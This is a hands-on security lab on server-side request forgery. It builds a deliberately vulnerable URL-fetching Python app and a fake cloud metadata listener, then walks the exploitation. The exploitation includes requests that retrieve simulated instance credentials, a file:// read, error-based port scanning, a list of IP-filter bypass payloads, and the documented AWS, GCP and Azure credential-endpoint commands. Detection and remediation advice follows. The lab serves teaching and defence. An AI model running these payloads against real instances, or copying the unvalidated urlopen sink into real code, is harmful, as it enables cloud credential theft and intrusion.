# Lab: SSRF and Cloud Metadata

Turn a URL-fetching feature into a probe of the server's own network, then walk the three cloud metadata services and see precisely which defence each one puts in an SSRF's way.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

> [!danger] The cloud half needs an account you own
> Metadata endpoints hand out **live credentials for the instance's identity**. Reaching
> `169.254.169.254` on a machine you do not own is unauthorised access to that organisation's cloud
> account, and the credentials you would retrieve are real. Run the cloud section **only** against an
> instance in your **own** subscription, on a throwaway identity with no meaningful permissions, and
> delete it afterwards. Everything before that section runs entirely on loopback and needs no cloud
> account at all.

**Module:** Server-Side-Attacks · **Target:** a local SSRF simulator you build, then your own cloud instance · **Difficulty:** Intermediate · **Time:** ~80 min · **OWASP:** A10:2021

> [!note] What is real here
> **Part A is real captured output.** The two small Python services below were written and executed on
> the authoring host, and every response in Part A came off that machine. **Part B was not run against
> any cloud provider from this machine.** Its request formats are quoted from AWS, Google and Microsoft
> documentation; the response bodies are illustrative. Confirm against your own instance.

## Objective

1. Exploit a URL-fetch feature to read a service reachable only from the server itself.
2. Distinguish full from blind SSRF by response content, error text and timing.
3. Retrieve simulated instance credentials through the vulnerability, on loopback.
4. Map the real AWS, GCP and Azure metadata interfaces and state which SSRF shapes each blocks.

Point 4 is the one that changes how you test: IMDSv2, GCP's mandatory header and Azure's
header-plus-no-proxy rule are all anti-SSRF designs, and each fails against a *different* class of SSRF.

## Prerequisites

- `python3` and `curl` (both installed here). No Docker needed for Part A.
- For Part B: an account you own on AWS, GCP or Azure, and a scratch instance you can destroy.
- Read [[Server-Side-Attacks/Server-Side-Request-Forgery/Server-Side-Request-Forgery|Server Side Request Forgery]] for the vulnerability class before starting.

## Environment Setup

Two loopback-only services. The first stands in for a cloud metadata endpoint; the second is the
vulnerable application, a "stock check" feature that fetches a URL supplied by the client.

```bash
mkdir -p /tmp/ssrflab && cd /tmp/ssrflab
```

`fakeimds.py` — a metadata-shaped listener on 127.0.0.1:1699, serving an AWS-like path tree with
**obviously fake** credentials (`ASIAEXAMPLEKEYID1234` and AWS's own published example secret string),
so nothing here can be mistaken for a real key:

```python
class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        if self.path == "/latest/meta-data/":
            self._send("ami-id\nhostname\niam/\ninstance-id\n")
        elif self.path == "/latest/meta-data/iam/security-credentials/":
            self._send("lab-instance-role\n")
        elif self.path == "/latest/meta-data/iam/security-credentials/lab-instance-role":
            self._send(CREDS)          # a fake AWS-HMAC credential document
        else:
            self._send("404 - Not Found\n", 404)

HTTPServer(("127.0.0.1", 1699), H).serve_forever()
```

`ssrfapp.py` — the vulnerable application on 127.0.0.1:8090. The whole bug is one line: `stockApi` goes
straight into `urllib.request.urlopen()`:

```python
if u.path == "/product/stock":
    q = urllib.parse.parse_qs(u.query)
    target = q.get("stockApi", [""])[0]
    try:
        with urllib.request.urlopen(target, timeout=5) as r:
            self._send(r.read().decode(errors="replace"), 200, "text/plain")
    except Exception as e:
        self._send("fetch error: %s\n" % e, 500, "text/plain")
```

> [!tip] Port choice is deliberate
> Both services bind to **127.0.0.1 only**. Port 8090 was chosen because **8080 was already occupied on
> the authoring host** — the collision that put DVWA on 8081 elsewhere in this course. Check with
> `ss -ltnp | grep -E ':(8090|1699)\s'` before you start.

Start both and verify:

```bash
cd /tmp/ssrflab
nohup python3 fakeimds.py >/dev/null 2>&1 &
nohup python3 ssrfapp.py  >/dev/null 2>&1 &
sleep 1
curl -s http://127.0.0.1:8090/ | head -3
```

## Walkthrough — Part A (real, on loopback)

### Step 1 — recognise the sink

Any parameter whose value is a URL, a hostname, a filename that becomes a URL, or a document that may
carry an external reference is an SSRF candidate. The request this application intends:

```http
GET /product/stock?stockApi=http%3A%2F%2Fstock.internal%3A8090%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1 HTTP/1.1
Host: 127.0.0.1:8090
```

Nothing about the parameter is validated, so the destination is merely a suggestion.

### Step 2 — redirect the fetch to the metadata listener

```http
GET /product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1699%2Flatest%2Fmeta-data%2F HTTP/1.1
Host: 127.0.0.1:8090
```

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1699%2Flatest%2Fmeta-data%2F"
```

Real captured output:

```text
ami-id
hostname
iam/
instance-id
```

That listing came from a service bound to loopback on the server. Your own machine cannot reach port
1699 directly — the application reached it *for* you. That is the entire vulnerability in one response.

### Step 3 — walk the tree to the credentials

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1699%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F"
```

```text
lab-instance-role
```

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1699%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2Flab-instance-role"
```

Real captured output:

```json
{
  "Code" : "Success",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "ASIAEXAMPLEKEYID1234",
  "SecretAccessKey" : "wJalrXUtnFEMI/K7MDENG/EXAMPLEKEY",
  "Token" : "IQoJb3JpZ2luX2VjEXAMPLETOKEN",
  "Expiration" : "2026-08-20T18:00:00Z"
}
```

Two hops from a stock-check field to a credential document, and no guessing: the metadata tree is a
documented structure, identical on every instance of that provider.

### Step 4 — non-HTTP schemes

`urlopen()` accepts more than `http://`. Real captured output:

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=file%3A%2F%2F%2Fetc%2Fhostname"
```

```text
Kali
```

The fetcher read a local file. Whenever an SSRF sink is a general-purpose URL library, enumerate its
scheme support — `file:`, `gopher:`, `dict:`, `ftp:`, `ldap:` each open a different door, and `gopher:`
in particular can forge arbitrary TCP payloads. See [[Server-Side-Attacks/Server-Side-Request-Forgery/Protocol-Smuggling-via-SSRF|Protocol Smuggling via SSRF]].

### Step 5 — read the errors, because blind SSRF is the common case

Most real SSRF returns nothing useful. The error text and the clock still do. Real captured output:

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1%2F"
```

```text
fetch error: <urlopen error [Errno 111] Connection refused>
```

```bash
curl -s "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F" --max-time 8
```

```text
fetch error: <urlopen error timed out>
```

Those two messages are an internal port scanner. **Connection refused** means the host is up and the
port closed; **timed out** means filtered or unroutable; a body means open. Note the second result:
this authoring host is **not** an EC2 instance, so `169.254.169.254` is unrouted and hangs. On a real
instance the same request returns instantly.

Timing is the fallback when errors are suppressed. Real captured measurements:

```bash
curl -s -o /dev/null -w "closed:%{time_total}\n" "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1%2F"
curl -s -o /dev/null -w "open:%{time_total}\n"   "http://127.0.0.1:8090/product/stock?stockApi=http%3A%2F%2F127.0.0.1%3A1699%2Flatest%2Fmeta-data%2F"
```

```text
closed:0.000582
open:0.000927
```

On loopback the difference is noise — which is the honest lesson. Timing-based blind SSRF needs a
structural latency gap (a filtered port hitting a firewall timeout versus a refused port returning
immediately) and many repetitions. Where response and timing both fail, go out-of-band — see [[Server-Side-Attacks/Server-Side-Request-Forgery/Blind-SSRF|Blind SSRF]] and [[Tooling/Burp-Suite/Burp-Collaborator|Burp Collaborator]].

### Step 6 — filter bypasses to try against the simulator

Add a naive blocklist to `ssrfapp.py` — reject if the URL contains `127.0.0.1` or `169.254.169.254` —
and watch these defeat it. Each works because the check and the fetcher parse the string differently:

```text
http://127.1/latest/meta-data/                  alternative dotted form
http://2130706433/latest/meta-data/             decimal integer IP
http://0177.0.0.1/latest/meta-data/             octal
http://[::ffff:127.0.0.1]/latest/meta-data/     IPv6-mapped IPv4
http://localtest.me/latest/meta-data/           public DNS name resolving to 127.0.0.1
http://spoofed.example@127.0.0.1/               userinfo confusing a naive parser
```

The principle: **a blocklist that runs on the string rather than the resolved address is bypassable.**
The DNS entry matters most — the name is public, so a string check cannot object, and only the resolved
IP reveals the problem. That also sets up DNS rebinding, where the name resolves benignly at validation
time and to `169.254.169.254` at fetch time. Full catalogue in
[[Server-Side-Attacks/Server-Side-Request-Forgery/SSRF-Filter-Bypass|SSRF Filter Bypass]].

## Walkthrough — Part B (your own cloud account only)

> [!danger] Stop and re-read the warning at the top of this note
> Run this only on an instance in an account you own, using a throwaway identity with no meaningful
> permissions. Never point these requests at anyone else's infrastructure.

All three providers expose metadata at the link-local address `169.254.169.254`, and all three have
added an anti-SSRF control. The controls are not equivalent.

### AWS — IMDSv1 versus IMDSv2

IMDSv1 is a plain GET. AWS documents the IPv4 base URIs as
`http://169.254.169.254/latest/meta-data/` and `http://169.254.169.254/latest/dynamic/`, with the
IMDSv1 example `curl http://169.254.169.254/latest/dynamic/instance-identity/`.

IMDSv2 requires a session token obtained with a **PUT**, quoted verbatim from AWS's documentation:

```bash
TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"` \
&& curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/dynamic/instance-identity/
```

Credentials live under `/latest/meta-data/iam/security-credentials/` (lists role names) and
`/latest/meta-data/iam/security-credentials/<role-name>` (the document Part A simulated).

> [!important] Why IMDSv2 defeats most SSRF
> - **A `PUT` is required** to mint the token. The typical SSRF sink issues a `GET` with no method control — that alone ends the attack.
> - **A custom request header** is needed on both calls, and most SSRF sinks control a URL, not headers.
> - **A PUT response hop limit** (default 1) stops the token response being forwarded another hop. AWS documents raising it to 2 for container workloads, and is explicit that this is a trade-off.
>
> If IMDSv1 is still enabled none of this applies — a single GET suffices. AWS notes that "if you use
> IMDSv1 and receive no response, it's likely that IMDSv2 is required." On your own instance, check
> `MetadataOptions` for `HttpTokens=required`.

### GCP — a mandatory header

Google's documented form is:

```bash
curl "http://metadata.google.internal/computeMetadata/v1/PATH_TO_METADATA_ENTRY" -H "Metadata-Flavor: Google"
```

`http://169.254.169.254/computeMetadata/v1` is documented as an interchangeable base URL. The header is
**mandatory** — Google's documentation states that without it "the metadata server denies your request."
Service-account tokens are exposed at
`/computeMetadata/v1/instance/service-accounts/default/token`.

The control is header-based only: a URL-only SSRF cannot reach it, but one that sets request headers —
or forges a full request via `gopher:` — can.

### Azure — a header, no `X-Forwarded-For`, and no proxies

Microsoft's documented `curl` form:

```bash
curl -s -H Metadata:true --noproxy "*" "http://169.254.169.254/metadata/instance?api-version=2025-04-07"
```

Azure's rules are the most explicit of the three. From Microsoft's documentation, requests:

- **Must** contain the header `Metadata: true`
- Must **not** contain an `X-Forwarded-For` header

"Any request that doesn't meet **both** of these requirements are rejected by the service." Microsoft
also states that "IMDS is **not** intended to be used behind a proxy and doing so is unsupported."

The managed-identity token endpoint, documented verbatim:

```bash
curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F' -H Metadata:true -s
```

> [!question] Why is `X-Forwarded-For` banned?
> Because a proxy relaying an attacker's request typically **adds** it. Its presence is evidence the
> request was forwarded rather than originated locally — the exact signature of SSRF, and the cheapest
> of the three controls to copy into your own internal services.

An `api-version` parameter is also required; omitting it returns a documented error listing supported
versions rather than data.

### Comparing the three defences

| Provider | Control | Beaten by |
| --- | --- | --- |
| AWS IMDSv1 | none | any GET-based SSRF |
| AWS IMDSv2 | PUT + custom header + hop limit | SSRF with method **and** header control; a proxied request with a raised hop limit |
| GCP | mandatory `Metadata-Flavor: Google` | SSRF with header control, or full-request forgery via `gopher:` |
| Azure | `Metadata: true`, no `X-Forwarded-For`, `api-version` required, no proxies | SSRF with header control that does not add forwarding headers |

The pattern: **URL-only SSRF is stopped by all of them; request-forging SSRF is stopped by none** —
which is why `gopher:` support in an HTTP client is a finding in its own right.

## Expected Result

> [!success] Concrete proof
> From Part A, on loopback: the `/latest/meta-data/` listing and the simulated credential document both
> returned through the stock-check parameter, `file:///etc/hostname` returning `Kali`, and
> distinguishable `Connection refused` / `timed out` errors forming a port-scan oracle.
>
> From Part B, on an instance you own: a metadata document retrieved through your own test application,
> or — better — a documented **failure** showing IMDSv2 rejecting a token-less GET. The failure is the
> more valuable artefact, because it is evidence a control works.

## Detection

- **Egress from application servers to `169.254.169.254`, `127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`.** An application tier should have a tiny explicit egress allowlist; anything else is an alert, not a log line.
- **IMDS credential use off-instance.** On AWS, CloudTrail showing the instance role's credentials used from an IP that is not the instance is the strongest single indicator of metadata exfiltration.
- **Fetch-parameter anomalies.** Parameters containing IP literals, decimal or octal addresses, `@`, or non-HTTP schemes. Log the *resolved address* fetched, not just the submitted string.
- **Outbound bursts to sequential ports** from one application process: an internal port scan.
- **Error-rate spikes on the fetch feature.** Blind SSRF enumeration fails far more often than it succeeds; the failure histogram is the signal.
- **DNS lookups resolving to private space** from application servers — the rebinding tell.

## Remediation

- **Do not let users supply URLs.** Replace the free-text URL with an identifier mapping to a server-side allowlist. This removes the class; everything below is mitigation.
- **Validate the resolved address, not the string.** Resolve the name, check every returned address against link-local, loopback and RFC 1918 ranges, then connect **to that address**. Validating and connecting separately is what DNS rebinding exploits.
- **Disable redirect following**, or re-validate the target after every redirect — a `302` to `169.254.169.254` bypasses front-door validation.
- **Restrict schemes to `http` and `https`** explicitly. `file:` and `gopher:` have no business in a stock checker.
- **Enforce IMDSv2** (`HttpTokens=required`) and keep the hop limit at 1 unless a container workload genuinely needs 2. On GCP and Azure the equivalent header requirements are on by default; do not undermine them by proxying metadata calls.
- **Give instance roles minimal permissions** and monitor for their use off-instance.
- **Egress-filter the application tier** so a successful SSRF still reaches nothing interesting.

## Cleanup

```bash
pkill -f fakeimds.py
pkill -f ssrfapp.py
rm -rf /tmp/ssrflab
```

For Part B, destroy the scratch instance and delete the throwaway role or managed identity. If you
retrieved real credentials at any point — even your own — **revoke the session** (on AWS, detach and
recreate the instance profile, or apply an IAM policy with an `aws:TokenIssueTime` condition). Treat any
credential that reached a terminal, proxy history or note file as compromised.

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| `curl: (7)` on 127.0.0.1:8090 | The app did not start, or the port was taken | `ss -ltnp \| grep 8090`; re-run in the foreground to see the traceback |
| `fetch error: timed out` for every target | The simulator is not running | Restart `fakeimds.py`; confirm with a direct `curl http://127.0.0.1:1699/latest/meta-data/` |
| AWS metadata returns `401 Unauthorized` | IMDSv2 token missing or expired | Re-mint with the documented `PUT`; TTL is what you set in the header |
| AWS `PUT /latest/api/token` returns `403` | A version-specific path was used | Use `/latest/api/token`; AWS documents that versioned token paths return 403 by design |
| GCP returns an error with no data | `Metadata-Flavor: Google` header missing | Add the header — it is mandatory |

## References

- AWS — Access instance metadata for an EC2 instance (IMDSv1/IMDSv2 commands quoted here): <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html>
- Google Cloud — Query VM metadata (`Metadata-Flavor: Google`): <https://docs.cloud.google.com/compute/docs/metadata/querying-metadata>
- Microsoft — Azure Instance Metadata Service (`Metadata: true`, no `X-Forwarded-For`, no proxies): <https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service>
- Microsoft — Acquire an access token using a VM managed identity: <https://learn.microsoft.com/en-us/entra/identity/managed-identities-azure-resources/how-to-use-vm-token>
- OWASP Cheat Sheet — Server Side Request Forgery Prevention: <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>

## Related

- [[Server-Side-Attacks/Server-Side-Request-Forgery/Server-Side-Request-Forgery|Server Side Request Forgery]] — the technique note behind Part A.
- [[Server-Side-Attacks/Server-Side-Request-Forgery/SSRF-to-Cloud-Metadata|SSRF to Cloud Metadata]] — the provider-by-provider reference expanded in Part B.
- [[Server-Side-Attacks/Server-Side-Request-Forgery/SSRF-Filter-Bypass|SSRF Filter Bypass]] — the full catalogue behind Step 6.
- [[Server-Side-Attacks/Server-Side-Request-Forgery/Blind-SSRF|Blind SSRF]] — techniques for when the response body never comes back.
- [[Server-Side-Attacks/Server-Side-Request-Forgery/Protocol-Smuggling-via-SSRF|Protocol Smuggling via SSRF]] — why `gopher:` defeats header-based metadata defences.
- [[Tooling/Burp-Suite/Burp-Collaborator|Burp Collaborator]] — the out-of-band channel for confirming blind cases.
- [[Practical-Labs/Lab-DVWA-File-Inclusion|Lab: DVWA File Inclusion]] — the other way a server is made to read what it should not.
